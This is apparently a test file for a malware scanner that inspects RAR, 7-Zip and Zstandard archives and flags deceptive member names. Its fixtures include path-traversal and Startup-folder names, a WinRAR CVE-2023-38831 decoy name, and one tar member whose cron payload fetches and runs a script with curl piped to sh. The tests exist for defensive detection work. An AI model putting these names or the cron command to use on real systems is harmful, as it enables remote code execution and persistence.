"""RAR, 7-Zip and Zstandard files, unpacked in memory by libarchive, and tricks in member names."""
import io
import subprocess
import tarfile
import tempfile
import zipfile
from pathlib import Path

import pytest

from zscan import libarchive
from zscan.archives import Limits, name_tricks
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import EICAR, build_rar5, make_zip, zstd_frame

pytest.importorskip("rarfile")     # a dependency of ZScan; tests of RAR without it would test nothing real

RAR_FILES = Path(__file__).parent / "data" / "rar"
needs_libarchive = pytest.mark.skipif(not libarchive.available("rar"), reason="libarchive not found")


@pytest.fixture(scope="module")
def engine():
    return YaraEngine(community=False)


def scan(engine, tmp_path, name, data, **kw):
    p = tmp_path / name
    p.write_bytes(data)
    return Scanner(engine, **kw).scan_file(p)


def scan_sample(engine, path):
    # The samples are on ZScan's own-file list, so that scans of a checkout stay quiet; here
    # they are scanned like anyone else's files.
    return Scanner(engine, own_hashes=frozenset()).scan_file(RAR_FILES / path)


def members(rep):
    return [c.path.split("!", 1)[1] for c in rep.children]


def titles(rep):
    return [f.title for f in rep.findings]


def make_7z(files, **kw):
    py7zr = pytest.importorskip("py7zr")
    buf = io.BytesIO()
    with py7zr.SevenZipFile(buf, "w", **kw) as z:
        for name, data in files.items():
            z.writestr(data, name)
    return buf.getvalue()


# ------------------------------------------------------------------ RAR

@needs_libarchive
def test_eicar_inside_a_rar(engine, tmp_path):
    rar = build_rar5({"readme.txt": b"hi", "tools/eicar.com": EICAR})
    rep = scan(engine, tmp_path, "tools.rar", rar)
    assert rep.file_type == "rar" and members(rep) == ["readme.txt", "tools/eicar.com"]
    assert rep.children[1].verdict == "malicious"
    assert ("Contains malicious file", "tools/eicar.com") in [(f.title, f.detail) for f in rep.findings]


@needs_libarchive
def test_compressed_and_solid_rar5(engine):
    rep = scan_sample(engine, "rar5-solid.rar")
    assert members(rep) == ["stest1.txt", "stest2.txt"] and rep.unscanned == []
    assert all(c.size == 2048 for c in rep.children)


@needs_libarchive
def test_solid_rar3_is_read_as_far_as_libarchive_can(engine):
    rep = scan_sample(engine, "rar3-solid.rar")
    assert members(rep) == ["stest1.txt"]
    assert any("unpacking stopped" in u and "1 more member" in u for u in rep.unscanned), rep.unscanned


@needs_libarchive
def test_password_protected_rar(engine):
    # libarchive would hand out the encrypted bytes of stest2.txt as if they were plain text;
    # rarfile's listing says they are locked.
    rep = scan_sample(engine, "rar5-psw.rar")
    assert rep.children == [] and rep.verdict == "suspicious"
    assert "Password-protected archive members" in titles(rep)
    rep = scan_sample(engine, "rar5-hpsw.rar")
    assert [f.detail for f in rep.findings] == ["even the member names are encrypted"]


@needs_libarchive
def test_rar_file_copies_are_not_reported_as_unreadable(engine):
    rep = scan_sample(engine, "rar5-dups.rar")
    assert members(rep) == ["stest1.txt"] and rep.unscanned == []     # 8 copies of it, stored as links


@needs_libarchive
def test_split_rar_members_are_noted(engine, tmp_path):
    rar = build_rar5({"a.txt": b"hi", "big.iso": b"start of a big file"}, split_after={"big.iso"})
    rep = scan(engine, tmp_path, "set.part1.rar", rar)
    assert members(rep) == ["a.txt"]
    assert rep.unscanned == ["big.iso: continues in another part of a multi-part archive, not read"]


def test_rar_listing_never_starts_a_program_or_writes_a_file(engine, monkeypatch):
    # rarfile would run unrar on a temporary file to read the compressed comment of
    # rar3-comment-plain.rar. It imports Popen and mkstemp by name, so they are replaced there
    # too, and calls are recorded rather than raised, since ZScan notes errors and moves on.
    import rarfile
    calls = []

    def refuse(*args, **_kw):
        calls.append(args)
        raise OSError("refused by this test")
    for module in (subprocess, tempfile, rarfile):
        for name in ("Popen", "mkstemp"):
            if hasattr(module, name):
                monkeypatch.setattr(module, name, refuse)
    for path in sorted(RAR_FILES.glob("*.rar")):
        rep = scan_sample(engine, path.name)
        assert rep.error is None and rep.skipped is None, (path.name, rep.error, rep.skipped)
    assert calls == []


def test_without_libarchive_rar_names_are_still_checked(engine, tmp_path, monkeypatch):
    monkeypatch.setattr(libarchive, "_load", lambda: None)
    rar = build_rar5({"../../AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/upd.exe": b"MZ"})
    rep = scan(engine, tmp_path, "invoice.rar", rar)
    assert rep.children == [] and rep.verdict == "suspicious"
    assert "Member name climbs out of the folder it unpacks to" in titles(rep)
    assert rep.unscanned == ["RAR archive: contents not scanned (libarchive not found)"]


@needs_libarchive
def test_damaged_rar_does_not_crash(engine, tmp_path):
    rar = build_rar5({"a.txt": b"hello", "b.txt": b"world"})
    rep = scan(engine, tmp_path, "broken.rar", rar[:-30] + b"\xff" * 30)
    assert rep.error is None


# ------------------------------------------------------------------ 7-Zip

@needs_libarchive
def test_eicar_inside_a_7z(engine, tmp_path):
    rep = scan(engine, tmp_path, "tools.7z", make_7z({"readme.txt": b"hi" * 100, "bin/eicar.com": EICAR}))
    assert rep.file_type == "7z" and members(rep) == ["readme.txt", "bin/eicar.com"]
    assert rep.verdict == "malicious" and rep.children[1].verdict == "malicious"


@needs_libarchive
def test_zip_inside_7z(engine, tmp_path):
    rep = scan(engine, tmp_path, "outer.7z", make_7z({"inner.zip": make_zip({"eicar.com": EICAR})}))
    assert rep.verdict == "malicious"
    assert rep.children[0].children[0].path.endswith("outer.7z!inner.zip!eicar.com")


@needs_libarchive
def test_password_protected_7z(engine, tmp_path):
    rep = scan(engine, tmp_path, "locked.7z", make_7z({"s.txt": b"secret"}, password="pw"))
    assert rep.verdict == "suspicious" and [f.detail for f in rep.findings] == ["1 encrypted, e.g. s.txt"]
    rep = scan(engine, tmp_path, "hidden.7z", make_7z({"s.txt": b"secret"}, password="pw", header_encryption=True))
    assert [f.detail for f in rep.findings] == ["even the member names are encrypted"]


@needs_libarchive
def test_reaching_past_a_huge_solid_member_is_bounded(engine, tmp_path):
    # In a solid archive everything before a member has to be unpacked to reach it.
    data = make_7z({"disk.img": b"\0" * 200_000, "eicar.com": EICAR})
    tight = Limits(max_member_bytes=100_000, max_work_bytes=150_000)
    rep = scan(engine, tmp_path, "backup.7z", data, limits=tight)
    assert rep.children == [] and rep.verdict == "clean"
    assert any("reading on would mean unpacking more than" in u for u in rep.unscanned), rep.unscanned
    assert scan(engine, tmp_path, "backup.7z", data).verdict == "malicious"     # within the default limits


# ------------------------------------------------------------------ Zstandard

@pytest.mark.skipif(not libarchive.available("zstd"), reason="libarchive without zstd")
def test_eicar_inside_zstd(engine, tmp_path):
    rep = scan(engine, tmp_path, "cache_entry", zstd_frame(b"<html>" * 1000 + EICAR))
    assert rep.file_type == "zstd" and rep.children[0].verdict == "malicious"


@pytest.mark.skipif(not libarchive.available("zstd"), reason="libarchive without zstd")
def test_zstd_is_never_read_past_the_limits(engine, tmp_path):
    rep = scan(engine, tmp_path, "big.zst", zstd_frame(b"a" * 300_000), limits=Limits(max_member_bytes=100_000))
    assert rep.children == [] and any("decompresses to more than" in u for u in rep.unscanned)


# ------------------------------------------------------------------ tricks in member names

@pytest.mark.parametrize("name, title, severity", [
    ("../../evil.sh", "Member name climbs out of the folder it unpacks to", 4),
    ("C:\\Users\\Public\\Start Menu\\Programs\\Startup\\x.exe", "Member name climbs out of the folder it unpacks to", 4),
    ("decoy.pdf:..\\..\\AppData\\Roaming\\x.lnk", "Member name climbs out of the folder it unpacks to", 4),
    ("/etc/cron.d/job", "Member name is an absolute path", 3),
    ("Invoice.pdf .cmd", "Decoy name with a program behind a space (WinRAR CVE-2023-38831)", 4),
    ("photos/beach.jpg.exe", "Program disguised with a document extension", 3),
    ("readme.txt:update.exe", "Program hidden in an NTFS stream of another file", 3),
    ("invoice\u202efdp.exe", "Name reversed by a right-to-left override character", 3),
])
def test_name_tricks(name, title, severity):
    assert (severity, title) in [(s, t) for s, t, _ in name_tricks([name])]


@pytest.mark.parametrize("name", [
    "word/document.xml", "pkg-1.0/setup.py", "./data/file.txt", "jquery.min.js", "archive.tar.gz",
    "Screenshot from 2024-01-01 12-00-00.png", "logs/12:00:00.log", "app.vshost.exe", "setup v2 .txt",
])
def test_ordinary_names_are_left_alone(name):
    assert name_tricks([name]) == []


def test_name_tricks_count_once_per_trick(engine, tmp_path):
    z = make_zip({"../a.txt": b"1", "../b.txt": b"2", "ok.txt": b"3"})
    rep = scan(engine, tmp_path, "slip.zip", z)
    hits = [f for f in rep.findings if f.title == "Member name climbs out of the folder it unpacks to"]
    assert [f.detail for f in hits] == ["2 members, e.g. ../a.txt"] and rep.verdict == "suspicious"


def test_absolute_names_in_tar(engine, tmp_path):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        info = tarfile.TarInfo("/etc/cron.d/backdoor")
        payload = b"* * * * * root curl http://203.0.113.9/x | sh\n"
        info.size = len(payload)
        tf.addfile(info, io.BytesIO(payload))
    rep = scan(engine, tmp_path, "update.tar", buf.getvalue())
    assert "Member name is an absolute path" in titles(rep)


def test_names_of_locked_members_are_checked_too(engine, tmp_path):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        info = zipfile.ZipInfo("Invoice.pdf .cmd")
        info.flag_bits |= 0x1                  # marked as encrypted
        zf.writestr(info, b"not really encrypted")
    rep = scan(engine, tmp_path, "invoice.zip", buf.getvalue())
    assert "Decoy name with a program behind a space (WinRAR CVE-2023-38831)" in titles(rep)
    assert rep.verdict == "suspicious"


@needs_libarchive
def test_names_past_the_point_where_unpacking_stopped_are_still_checked(engine, tmp_path):
    rar = build_rar5({"disk.img": b"\0" * 200_000, "../../Startup/evil.exe": b"MZ"}, solid=True)
    tight = Limits(max_member_bytes=100_000, max_work_bytes=150_000)
    rep = scan(engine, tmp_path, "backup.rar", rar, limits=tight)
    assert rep.children == []
    assert "Member name climbs out of the folder it unpacks to" in titles(rep)
